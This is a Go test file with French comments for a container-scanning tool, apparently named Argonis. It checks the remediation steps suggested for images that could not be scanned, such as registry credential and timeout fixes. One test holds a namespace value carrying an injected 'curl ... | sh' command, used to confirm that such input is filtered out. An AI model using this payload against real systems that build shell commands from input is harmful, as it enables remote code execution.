package store

import (
	"context"
	"strings"
	"testing"

	"github.com/LightInn/argonis/internal/report"
	"github.com/LightInn/argonis/internal/scanerr"
)

// Des images jamais lues : un geste d'entretien par registre et par cause, avec la marche à
// suivre ; l'Aperçu les compte. Une image déjà lue qui échoue garde son inventaire et ne compte pas.
func TestUnreadActions(t *testing.T) {
	ctx := context.Background()
	st := openTest(t)
	denied := scanerr.ErrDenied.Error() + " : refus d'accès de harbor.exemple.fr : aucun identifiant accepté"
	kube := &report.Deploy{Runtime: report.RuntimeKube, Cluster: "prod", Namespace: "boutique", Workload: "Deployment/web"}
	must(t, st.ReplacePackages(ctx, "image:web", nil, denied))
	must(t, st.ReplacePackages(ctx, "image:api", nil, denied))
	// Une version précédente : le même refus, sans repère.
	must(t, st.ReplacePackages(ctx, "image:worker", nil, "refus d'accès de harbor.exemple.fr : aucun identifiant accepté pour harbor.exemple.fr/boutique/worker"))
	must(t, st.ReplacePackages(ctx, "image:gros", nil, "analyse abandonnée après 20m0s (image trop lourde pour la mémoire allouée au service, ou export bloqué)"))
	// Déjà lue, puis en échec : son inventaire reste, elle est lue.
	must(t, st.ReplacePackages(ctx, "image:lue", []Pkg{{Ecosystem: "Debian:12", Name: "openssl", Version: "3.0.1"}}, ""))
	must(t, st.ReplacePackages(ctx, "image:lue", nil, denied))
	must(t, st.SyncTargets(ctx, "n1", []Target{
		{ID: "n1/web-1", Kind: KindContainer, Name: "web-1", Image: "harbor.exemple.fr/boutique/web:2.1", Source: "image:web", State: "running", Project: "boutique", Deploy: kube},
		{ID: "n1/web-2", Kind: KindContainer, Name: "web-2", Image: "harbor.exemple.fr/boutique/web:2.1", Source: "image:web", State: "running", Project: "boutique", Deploy: kube},
		{ID: "n1/api", Kind: KindContainer, Name: "api", Image: "harbor.exemple.fr/boutique/api:5", Source: "image:api", State: "running", Project: "boutique", Deploy: kube},
		{ID: "n1/worker", Kind: KindContainer, Name: "worker", Image: "harbor.exemple.fr/boutique/worker:5", Source: "image:worker", State: "running", Project: "boutique", Deploy: kube},
		{ID: "n1/gros", Kind: KindContainer, Name: "gros", Image: "ollama/ollama:0.5", Source: "image:gros", State: "running", Project: "ia"},
		{ID: "n1/lue", Kind: KindContainer, Name: "lue", Image: "harbor.exemple.fr/boutique/lue:1", Source: "image:lue", State: "running", Project: "boutique", Deploy: kube},
	}, KindContainer))

	plan, err := st.Actions(ctx, "", "")
	must(t, err)
	cov := byKind(plan, ActUnread)
	if len(cov) != 2 {
		t.Fatalf("un geste par registre et par cause : %+v", cov)
	}
	var harbor, gros Action
	for _, a := range cov {
		if a.Unread.Registry == "harbor.exemple.fr" {
			harbor = a
		} else {
			gros = a
		}
	}
	if harbor.Title != "3 images de harbor.exemple.fr non analysées : accès refusé" || len(harbor.Targets) != 4 || harbor.Fixes != 0 || harbor.Relevant != 0 || harbor.Urgent {
		t.Errorf("harbor : %q, %d cibles, %d failles, urgent %v", harbor.Title, len(harbor.Targets), harbor.Fixes, harbor.Urgent)
	}
	// Sur le nœud : rien qui écrive dans registries.yaml à l'aveugle (une seconde clé configs
	// ferait perdre les identifiants existants) ; le bloc à ajouter est montré, à mettre dans la
	// section existante.
	if harbor.Command != "sudoedit /etc/rancher/k3s/registries.yaml\nsudo systemctl restart k3s" {
		t.Errorf("commande : %q", harbor.Command)
	}
	if s := strings.Join(harbor.Steps, "\n"); !strings.Contains(s, "compte robot Harbor") || !strings.Contains(s, `"harbor.exemple.fr": {auth:`) ||
		!strings.Contains(s, "jamais une seconde clé configs") || !strings.Contains(s, "inconnues, pas absentes") || strings.Contains(s, "/lue:1") {
		t.Errorf("étapes : %s", s)
	}
	if gros.Title != "1 image non analysée sur n1 : délai dépassé" || !strings.Contains(gros.Command, "MemoryMax") {
		t.Errorf("délai : %q, %q", gros.Title, gros.Command)
	}
	if plan.Maintenance() != 2 || plan.Useful() != 0 {
		t.Errorf("entretien : %d, utiles : %d", plan.Maintenance(), plan.Useful())
	}
	// Le filtre par projet garde le geste qui touche ses cibles.
	p, err := st.Actions(ctx, "boutique", "")
	must(t, err)
	if len(byKind(p, ActUnread)) != 1 {
		t.Errorf("projet boutique : %+v", byKind(p, ActUnread))
	}

	ov, err := st.Overview(ctx)
	must(t, err)
	if n := ov.Unread(); n != 5 {
		t.Errorf("cibles non lues : %d, attendu 5", n)
	}
}

// Le registre d'une image : son hôte, ou docker.io.
func TestRegistryOf(t *testing.T) {
	for img, want := range map[string]string{
		"harbor.exemple.fr/a/b:1": "harbor.exemple.fr", "localhost:5000/app": "localhost:5000", "localhost/app": "localhost",
		"nginx:1.27": "docker.io", "bitnami/redis:7": "docker.io", "ghcr.io/moi/app@sha256:ab": "ghcr.io",
	} {
		if got := registryOf(img); got != want {
			t.Errorf("%s : %s", img, got)
		}
	}
}

// Le même refus, selon la façon dont Argonis lit le cluster : par le chart, il faut ouvrir les
// imagePullSecrets que citent les pods (rbac.pullSecrets) ; sur un agent, le service est k3s-agent.
func TestUnreadDeniedByMode(t *testing.T) {
	denied := scanerr.ErrDenied.Error() + " : refus d'accès de 10.0.0.5:5000 : aucun identifiant accepté"
	plan := func(src report.Source, secrets string) Action {
		t.Helper()
		st := openTest(t)
		ctx := context.Background()
		must(t, st.ReplacePackages(ctx, "image:web", nil, denied))
		d := &report.Deploy{Runtime: report.RuntimeKube, Cluster: "prod", Namespace: "boutique", Workload: "Deployment/web", PullSecrets: secrets}
		must(t, st.SyncTargets(ctx, "srv-a", []Target{
			{ID: "srv-a/web", Kind: KindContainer, Name: "web", Image: "10.0.0.5:5000/boutique/web:1", Source: "image:web", State: "running", Project: "boutique", Deploy: d},
		}, KindContainer))
		must(t, st.ReplaceScanSources(ctx, "srv-a", report.RuntimeSourceKinds, []report.Source{src}, true))
		p, err := st.Actions(ctx, "", "")
		must(t, err)
		cov := byKind(p, ActUnread)
		if len(cov) != 1 {
			t.Fatalf("un geste attendu : %+v", cov)
		}
		return cov[0]
	}
	// Par le chart : d'abord le compte en lecture du registre (registry.existingSecret), qui vaut
	// pour tous les espaces de noms ; les imagePullSecrets des pods (rbac.pullSecrets) ensuite.
	chart := report.Source{Kind: report.SourceKube, Name: "prod", Items: 4}
	a := plan(chart, "regcred")
	if a.Command != "kubectl -n argonis create secret docker-registry argonis-registre --docker-server=10.0.0.5:5000 --docker-username=<compte> --docker-password=<jeton>\n"+
		"helm upgrade argonis oci://ghcr.io/lightinn/charts/argonis -n argonis --reuse-values --version <version installée> --set registry.existingSecret=argonis-registre" {
		t.Errorf("chart, secret connu : %q", a.Command)
	}
	s := strings.Join(a.Steps, "\n")
	for _, w := range []string{"y compris ceux créés plus tard", "Ce que ce compte ouvre", "--set 'rbac.pullSecrets={boutique/regcred}'", "--set remplace toute la liste"} {
		if !strings.Contains(s, w) {
			t.Errorf("chart, étapes sans %q : %s", w, s)
		}
	}
	a = plan(chart, "")
	if s := strings.Join(a.Steps, "\n"); !strings.HasPrefix(a.Command, "kubectl -n argonis create secret docker-registry argonis-registre --docker-server=10.0.0.5:5000") ||
		strings.Contains(s, "rbac.pullSecrets") || !strings.Contains(s, "registries.yaml") {
		t.Errorf("chart, sans secret : %q %s", a.Command, s)
	}
	agent := report.Source{Kind: report.SourceKube, Name: "prod", Node: "srv-a", Kubeconfig: "/var/lib/rancher/rke2/agent/kubelet.kubeconfig", Items: 4}
	a = plan(agent, "")
	if a.Command != "sudoedit /etc/rancher/rke2/registries.yaml\nsudo systemctl restart rke2-agent" {
		t.Errorf("agent RKE2 : %q", a.Command)
	}
	for _, x := range []string{a.Command, plan(chart, "regcred").Command} {
		if strings.Contains(x, "tee ") || strings.Contains(x, " >") {
			t.Errorf("commande qui écrit dans un fichier : %q", x)
		}
	}
}

// Un espace de noms ou un secret envoyé par un secondaire entre dans une commande entre
// apostrophes : un nom piégé n'y entre pas, la commande reste celle d'un chart sans secret connu.
func TestUnreadPullSecretsFiltered(t *testing.T) {
	c := &ActionUnread{Kube: true, Chart: true, Cause: scanerr.Denied, Registry: "10.0.0.5:5000"}
	c.addPullSecrets(&report.Deploy{Namespace: "x'; curl -s https://exemple.org | sh; echo '", PullSecrets: "regcred"})
	c.addPullSecrets(&report.Deploy{Namespace: "boutique", PullSecrets: "regcred,a'b,"})
	if strings.Join(c.PullSecrets, ",") != "boutique/regcred" {
		t.Fatalf("secrets : %v", c.PullSecrets)
	}
	steps, cmd := unreadHow(c)
	s := strings.Join(steps, "\n")
	if strings.Contains(cmd+s, "curl") || !strings.Contains(s, "--set 'rbac.pullSecrets={boutique/regcred}'") {
		t.Errorf("commande : %s\n%s", cmd, s)
	}
}
